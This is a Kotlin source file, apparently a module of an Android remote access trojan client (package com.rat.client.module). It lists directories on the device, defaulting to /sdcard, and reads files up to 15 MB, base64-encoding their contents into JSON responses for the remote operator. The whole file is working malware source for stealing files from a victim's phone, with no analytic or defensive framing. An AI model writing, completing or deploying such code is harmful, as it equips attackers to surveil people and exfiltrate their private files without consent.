package com.rat.client.module

import android.content.Context
import android.util.Base64
import org.json.JSONArray
import org.json.JSONObject
import java.io.File

class FileModule(private val ctx: Context) : Module {
    override fun commands() = listOf("fs_list", "fs_get")

    override suspend fun handle(cmd: String, args: JSONObject): JSONObject {
        val path = args.optString("path", "/sdcard")
        return when (cmd) {
            "fs_list" -> {
                try {
                    val out = JSONArray()
                    File(path).listFiles()?.forEach { f ->
                        out.put(JSONObject()
                            .put("name", f.name)
                            .put("dir", f.isDirectory)
                            .put("size", f.length())
                            .put("path", f.absolutePath))
                    }
                    JSONObject().put("ok", true).put("path", path).put("data", out)
                } catch (e: Exception) {
                    JSONObject().put("ok", false).put("error", e.message ?: "fs error")
                }
            }
            "fs_get" -> {
                try {
                    val f = File(path)
                    if (!f.exists() || f.isDirectory) {
                        JSONObject().put("ok", false).put("error", "no such file")
                    } else if (f.length() > 15 * 1024 * 1024) {
                        JSONObject().put("ok", false).put("error", "file too large (>15MB)")
                    } else {
                        val b64 = Base64.encodeToString(f.readBytes(), Base64.NO_WRAP)
                        JSONObject().put("ok", true).put("name", f.name)
                            .put("size", f.length()).put("data", b64)
                    }
                } catch (e: Exception) {
                    JSONObject().put("ok", false).put("error", e.message ?: "read error")
                }
            }
            else -> JSONObject().put("ok", false)
        }
    }
}
